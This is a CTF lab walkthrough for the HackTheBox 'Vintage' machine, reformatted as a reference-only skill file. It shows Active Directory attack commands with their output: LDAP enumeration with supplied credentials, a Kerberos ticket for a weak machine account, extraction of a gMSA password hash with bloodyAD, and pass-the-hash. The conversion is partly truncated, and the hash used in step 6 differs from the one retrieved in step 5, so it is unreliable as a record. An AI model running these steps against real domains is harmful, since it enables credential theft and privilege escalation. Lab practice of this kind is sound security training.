---
id: challenge-walkthrough-543850
name: Walkthrough (2aa34f)
description: 1,Recon There is an ldap server in 3268, as well as a Kerberos service and a 5985winrm service. Then we can find another domain FS01.vintage.htb We can also use bloodhound to collect the information of this domain It can be found that L.BIANCHI_ADM@VINTAGE.HTB is in the domain administrator group and has administrator privileges. And GMSA01$@VINTAGE.HTB can add himself to the Administrators group Intra-domain relations: From FS01 to GMSA01, we can see that FS01 can read GMS's password Then GMS can add itself to the administrator group Then let's exploit it step by step Set the environment vari
category: misc
triggers: [walkthrough, networking, ctf 11]
tools: [python, file, hashcat, evil-winrm]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-29e7c01b620e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket, bloodhound]
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-29e7c01b620e.json` (`TECH-0AD147671DC8F05C`)
**Source validation:** `imported`

## When to use

- Walkthrough
- networking
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** Machine Information As is common in real life Windows pentests, you will start the Vintage box with credentials for the following account: P.Rosa / Rosaisbest123

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2025-01-02 10:52:22Z) 135/tcp open msrpc Microsoft Windows RPC 139/tcp open netbios-ssn Microsoft Windows netbios-ssn 389/tcp open ldap Microsoft Windows Active Directory LDAP (Domain: vintage.htb0., Site: Default-First-Site-Name) 445/tcp open microsoft-ds? 464/tcp open kpasswd5? 593/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0 636/tcp open tcpwrapped 3268/tc

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: ldapsearch -x -H ldap://{target_ip} -D "P.Rosa@vintage.htb" -w "Rosaisbest123" -b "DC=vintage,DC=htb" "(objectClass=user)" sAMAccountName memberOf # extended LDIF # # LDAPv3 # base with scope subtree # filter: (objectClass=user) # requesting: sAMAccountName memberOf # # Administrator, Users, vintage.htb dn: CN=Administrator,CN=Users,DC=vintage,DC=htb memberOf: CN=Group Policy Creator Owners,CN=Users,DC=vintage,DC=htb memberOf: CN=Domain Admins,CN=Users,DC=vintage,DC=htb memberOf: CN=Enterprise Admins,CN=Users,DC=vintage,DC=htb memberOf: CN=Schema Admins,CN=Users,DC=vintage,DC=htb memberOf: CN=Administrators,CN=Builtin,DC=vintage,DC=htb sAMAccountName: Administrator # Guest, Users, vintage.htb dn: CN=Guest,CN=Users,DC=vintage,DC=htb memberOf: CN=Guests,CN=Builtin,DC=vintage,DC=htb sAMAccountName: Guest # DC01, Domain Controllers, vintage.htb dn: CN=DC01,OU=Domain Controllers,DC=vintage,DC=htb sAMAccountName: DC01$

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
impacket-getTGT  -dc-ip {target_ip} vintage.htb/FS01$:fs01
```

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: bloodyAD --host dc01.vintage.htb -d "VINTAGE.HTB" --dc-ip {target_ip} -k get object 'GMSA01$' --attr msDS-ManagedPassword distinguishedName: CN=gMSA01,CN=Managed Service Accounts,DC=vintage,DC=htb msDS-ManagedPassword.NTLM: aad3b435b51404eeaad3b435b51404ee:b3a15bbdfb1c53238d4b50ea2c4d1178 msDS-ManagedPassword.B64ENCODED: cAPhluwn4ijHTUTo7liDUp19VWhIi9/YDwdTpCWVnKNzxHWm2Hl39sN8YUq3hoDfBcLp6S6QcJOnXZ426tWrk0ztluGpZlr3eWU9i6Uwgkaxkvb1ebvy6afUR+mRvtftwY1Vnr5IBKQyLT6ne3BEfEXR5P5iBy2z8brRd3lBHsDrKHNsM+Yd/OOlHS/e1gMiDkEKqZ4dyEakGx5TYviQxGH52ltp1KqT+Ls862fRRlEzwN03oCzkLYg24jvJW/2eK0aXceMgol7J4sFBY0/zAPwEJUg1PZsaqV43xWUrVl79xfcSbyeYKL0e8bKhdxNzdxPlsBcLbFmrdRdlKvE3WQ==

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
# impacket-getTGT vintage.htb/GMSA01$ -hashes aad3b435b51404eeaad3b435b51404ee:a317f224b45046c1446372c4dc06ae53

Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in GMSA01$.ccache

└─#  export KRB5CCNAME=GMSA01\$.ccache
```

## Placeholders to review

`FS01`, `GMSA01`, `LLC`, `KRB5CCNAME`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
